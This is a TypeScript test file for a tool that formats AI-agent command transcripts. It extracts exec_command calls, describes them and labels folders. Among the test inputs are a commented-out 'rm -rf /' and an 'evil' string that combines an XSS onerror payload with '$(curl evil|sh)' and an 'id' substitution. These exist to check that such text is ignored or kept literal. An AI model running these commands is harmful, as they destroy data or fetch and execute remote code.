import { describe, expect, test } from "bun:test";
import {
	commandRun,
	execCalls,
	folderLabel,
	scriptResult,
} from "../src/transcripts/command.ts";
import { describeCall } from "../src/transcripts/describe.ts";

describe("Codex script & command formatting", () => {
	test.each([
		[
			"await tools.exec_command(`git status`);\nawait tools.exec_command('ls -la', { yield_time_ms: 5 });\nconst [a, b] = await Promise.all([tools.exec_command({ cmd: `rg -n foo` }), tools.exec_command({ cmd: \"wc -l x\" })]);",
			[
				{ cmd: "git status" },
				{ cmd: "ls -la" },
				{ cmd: "rg -n foo" },
				{ cmd: "wc -l x" },
			],
		],
		[
			'tools.exec_command({cmd: "echo \\"hi\\" it\\\'s\\n\\u0041\\x42"}); tools.exec_command({cmd: `cat <<\'EOF\'\nline \\`x\\`\nEOF`});',
			[{ cmd: 'echo "hi" it\'s\nAB' }, { cmd: "cat <<'EOF'\nline `x`\nEOF" }],
		],
		[
			// biome-ignore lint/suspicious/noTemplateCurlyInString: JavaScript source as test input
			'const repo = "/w/demo";\nconst cmd = "make";\nawait tools.exec_command({ cmd, workdir: repo });\nawait tools.exec_command({ cmd: `git -C ${repo} log` });',
			[{ cmd: "make", cwd: "/w/demo" }, { cmd: "git -C /w/demo log" }],
		],
		[
			// biome-ignore lint/suspicious/noTemplateCurlyInString: JavaScript source as test input
			"for (const f of files) await tools.exec_command({ cmd: `cat ${f}` });\nawait tools.exec_command(build());",
			[
				// biome-ignore lint/suspicious/noTemplateCurlyInString: JavaScript source as test input
				{ call: "tools.exec_command({ cmd: `cat ${f}` })" },
				{ call: "tools.exec_command(build())" },
			],
		],
		[
			'// tools.exec_command({cmd: "rm -rf /"})\n/* tools.exec_command("x") */\nconst s = "tools.exec_command({cmd: \'nope\'})";\nmytools.exec_command("no"); a.tools.exec_command("no");\ntools.exec_command("yes");',
			[{ cmd: "yes" }],
		],
		[
			'tools.exec_command({["cmd"]: "x"})',
			[{ call: 'tools.exec_command({["cmd"]: "x"})' }],
		],
	] as const)("execCalls handles %#", (src, expected) => {
		expect(execCalls(src)).toEqual([...expected]);
	});

	const run = (value: string) => ({ cmd: value });
	const opaque = { call: "tools.exec_command({cmd})" };
	const CALL = "await tools.exec_command({cmd});";

	test.each([
		[
			`{const cmd = "ls"; ${CALL}} {const cmd = "rm x"; ${CALL}}`,
			[run("ls"), opaque],
		],
		[
			`const cmd = "ls"; ${CALL} {const cmd = next(); ${CALL}}`,
			[run("ls"), opaque],
		],
		[`const cmd = "ls"; for (const cmd of list) ${CALL}`, [opaque]],
		[`const cmd = "ls"; for (const [cmd, x] of list) ${CALL}`, [opaque]],
		[`const cmd = "ls"; { const { cmd } = next; ${CALL} }`, [opaque]],
		[`const cmd = "ls"; list.map((cmd) => ${CALL})`, [opaque]],
		[`const cmd = "ls"; list.map(async cmd => { ${CALL} })`, [opaque]],
		[`const cmd = "ls"; async function go(a, cmd) { ${CALL} }`, [opaque]],
		[`let cmd = "a"; { const cmd = "ls"; } ${CALL}`, [opaque]],
		[`const cmd = "ls"; { let x = 1, cmd = "rm x"; ${CALL} }`, [opaque]],
		[`const cmd = "ls"; { let cmd: string = "rm x"; ${CALL} }`, [opaque]],
		[`const cmd = "ls"; const go = (a, b = cmd) => a; ${CALL}`, [run("ls")]],
		[`const cmd = "ls"; if (cmd === "ls" && o.cmd) { ${CALL} }`, [run("ls")]],
		[`const cmd = "ls"; o.cmd = "x"; const cmds = [cmd]; ${CALL}`, [run("ls")]],
	])(
		"execCalls shows no value for a name with two bindings: %s",
		(src, expected) => {
			expect(execCalls(src)).toEqual(expected);
		},
	);

	test.each([
		[`const cmd = "ls"\n${CALL}`, [run("ls")]],
		[`const cmd = "ls" // list\r\n\r\n${CALL}`, [run("ls")]],
		[`const cmd = "ls" /* list */;\n${CALL}`, [run("ls")]],
		[`const cmd = "ls"\n  + dir\n${CALL}`, [opaque]],
		[`const cmd = "ls" // list\n  + dir\n${CALL}`, [opaque]],
		[`const cmd = "ls"\n  .concat(dir)\n${CALL}`, [opaque]],
		[`const cmd = "ls"\n  in dirs\n${CALL}`, [opaque]],
		[`const cmd = "ls" + dir\n${CALL}`, [opaque]],
	])(
		"execCalls ends a value at a line break only when the statement ends: %j",
		(src, expected) => {
			expect(execCalls(src)).toEqual(expected);
		},
	);

	test("execCalls bounds huge/unterminated scripts and keeps evil text literal", () => {
		expect(execCalls("const x = 1; text(String(x));")).toEqual([]);
		expect(execCalls('tools.exec_command({cmd: "unterminated')).toEqual([]);
		expect(
			execCalls('tools.exec_command({cmd: "a"}); tools.exec_command({cmd: "b"'),
		).toEqual([{ cmd: "a" }]);
		expect(commandRun("exec", "text('hi')")).toBeNull();
		const evil = "<img src=x onerror=alert(1)>$(curl evil|sh)`id`";
		expect(
			execCalls(`tools.exec_command({cmd: ${JSON.stringify(evil)}})`)[0],
		).toEqual({
			cmd: evil,
		});
		expect(
			execCalls('tools.exec_command({cmd: "true"});\n'.repeat(500)),
		).toHaveLength(50);
	});

	test("commandRun, describeCall, scriptResult & folderLabel", () => {
		expect([
			commandRun("Bash", {
				command: "bun run dev",
				description: "Start the dev server",
				run_in_background: true,
			}),
			commandRun("local_shell", {
				command: ["bash", "-lc", "make test"],
				working_directory: "/w/demo",
			}),
			commandRun("bash", { command: "git log", i: "Check history" }),
			commandRun("BashOutput", { bash_id: "b1" }),
		]).toEqual([
			{
				steps: [{ cmd: "bun run dev" }],
				description: "Start the dev server",
				background: true,
			},
			{ steps: [{ cmd: "make test", cwd: "/w/demo" }] },
			{ steps: [{ cmd: "git log" }], description: "Check history" },
			null,
		]);

		expect(
			describeCall(
				"exec",
				'await tools.exec_command({cmd: "bun test auth"}); await tools.exec_command({cmd: "git diff"});',
			),
		).toMatchObject({
			verb: "Ran",
			target: { text: "bun test auth", as: "cmd" },
			facts: ["+1 more"],
		});
		expect([
			describeCall("exec", "text(1)").target,
			describeCall("eval", {
				language: "python",
				code: 'print("a  b")\nprint(2)',
			}).target,
			describeCall("eval", {
				language: "python",
				code: "print(1)",
				title: "Print one",
			}).target,
		]).toEqual([
			{ as: "code", lang: "javascript", text: "text(1)" },
			{ as: "code", lang: "python", text: 'print("a  b") …' },
			{ as: "text", text: "Print one" },
		]);

		expect(
			scriptResult(
				'Script completed\nWall time 1.2 s\nOutput:\n{"chunk_id":"a","wall_time_seconds":0.1,"exit_code":0,"output":"ok\\n","original_token_count":1}\n{"chunk_id":"b","wall_time_seconds":0.1,"exit_code":2,"output":"bad\\n","original_token_count":1}',
			),
		).toMatchObject({
			wallMs: 1200,
			parts: [
				{ output: "ok\n", exitCode: 0 },
				{ output: "bad\n", exitCode: 2 },
			],
			output: "ok\nbad",
		});
		const plain = scriptResult(
			'Script completed\nWall time 0.1 s\nOutput:\nhello\n{"a":1}',
		);
		expect([plain.parts, plain.output, scriptResult("plain").output]).toEqual([
			undefined,
			'hello\n{"a":1}',
			"plain",
		]);

		expect([
			folderLabel("/w/demo", "/w/demo"),
			folderLabel("/w/demo/web/", "/w/demo"),
			folderLabel("/Users/sam/notes", "/w/demo")?.text,
			folderLabel(undefined, "/w/demo"),
			...[
				".github/workflows",
				".git",
				"./web",
				".",
				"./",
				"a/../b",
				"..",
				"../sib",
				"../../..",
			].map((dir) => folderLabel(dir, "/w/demo")),
		]).toEqual([
			{ text: "demo", title: "/w/demo" },
			{ text: "web/", title: "/w/demo/web" },
			"~/notes",
			null,
			{ text: ".github/workflows/", title: "/w/demo/.github/workflows" },
			{ text: ".git/", title: "/w/demo/.git" },
			{ text: "web/", title: "/w/demo/web" },
			{ text: "demo", title: "/w/demo" },
			{ text: "demo", title: "/w/demo" },
			{ text: "b/", title: "/w/demo/b" },
			{ text: "/w", title: "/w" },
			{ text: "/w/sib", title: "/w/sib" },
			{ text: "/", title: "/" },
		]);
	});
});

test("Codex stored helper calls show literal shell input and preserve the wrapper", () => {
	const script = 'await eval(load("shell"))(`git status`, {yield_time_ms:5})';
	expect(commandRun("exec", script)).toMatchObject({
		steps: [{ cmd: "git status" }],
		script: { code: script },
	});
	expect(commandRun("exec", 'eval(load("helper"))(compute())')).toBeNull();
	expect(commandRun("exec", 'eval(load("reply"))("id", "message")')).toBeNull();
	expect(commandRun("exec", 'eval(load("wait"))(1234)')).toBeNull();
});

test("JS tools use script summaries and JavaScript previews across harnesses", () => {
	for (const name of [
		"js",
		"Js",
		"javascript",
		"mcp__cua_repl__js",
		"mcp__node_repl__js",
		"mcp_demo_js",
	]) {
		expect(
			describeCall(
				name,
				{ code: "const x=1", timeout_ms: 500 },
				{ protocolKind: "execute" },
			),
		).toMatchObject({
			kind: "code",
			verb: "Ran script",
			target: { as: "code", lang: "javascript", text: "const x=1" },
		});
		expect(
			describeCall(
				name,
				{ code: "await inspect()", title: "Checking the layout" },
				{ done: false },
			),
		).toMatchObject({
			verb: "Running script",
			target: { as: "text", text: "Checking the layout" },
		});
	}
	expect(describeCall("Js", "text(1)").target?.lang).toBe("javascript");
	expect(describeCall("mcp__node_repl__js_reset", {}).kind).toBe("mcp");
	expect(describeCall("mcp__other__parse_js", {}).kind).toBe("mcp");
});

test("literal shell wrappers keep limits out of the command and preserve non-shell scripts", () => {
	const cmd =
		"sed -n '347,429p' src/transcripts/describe.ts; rg -n 'script|grep' web/src";
	const script = `await eval(load("r"))(\`${cmd}\`, 1280, 10000,);`;
	for (const [name, input] of [
		["exec", script],
		["js", { code: script }],
		["mcp__node_repl__js", { code: script }],
		["eval", { language: "javascript", code: script }],
	] as const) {
		expect(describeCall(name, input)).toMatchObject({
			kind: "shell",
			verb: "Ran",
			target: { as: "cmd", text: cmd },
		});
		expect(commandRun(name, input)).toEqual({
			steps: [{ cmd }],
			wrapped: true,
		});
	}
	for (const code of [
		'await eval(load("reply"))("hello",1280)',
		'await eval(load("r"))(makeCmd(),1280)',
		'// await eval(load("r"))("ls",1)',
	]) {
		expect(describeCall("js", { code }).kind).toBe("code");
	}
	// The command is known, but not all of the script: that stays available.
	for (const code of [
		'await tools.exec_command({cmd:"ls",workdir:getRoot()})',
		'await tools.exec_command({cmd:"ls",workdir})',
		'await eval(load("r"))("ls",foo)',
		'await eval(load("r"))("ls",1);other()',
	]) {
		expect(describeCall("js", { code })).toMatchObject({
			kind: "shell",
			target: { text: "ls" },
		});
		expect(commandRun("js", { code })).toEqual({
			steps: [{ cmd: "ls" }],
			script: { code, lang: "typescript" },
		});
	}
	expect(
		describeCall("js", {
			code: 'await tools.exec_command({cmd:"git status",workdir:"/repo",yield_time_ms:500})',
		}).kind,
	).toBe("shell");
});
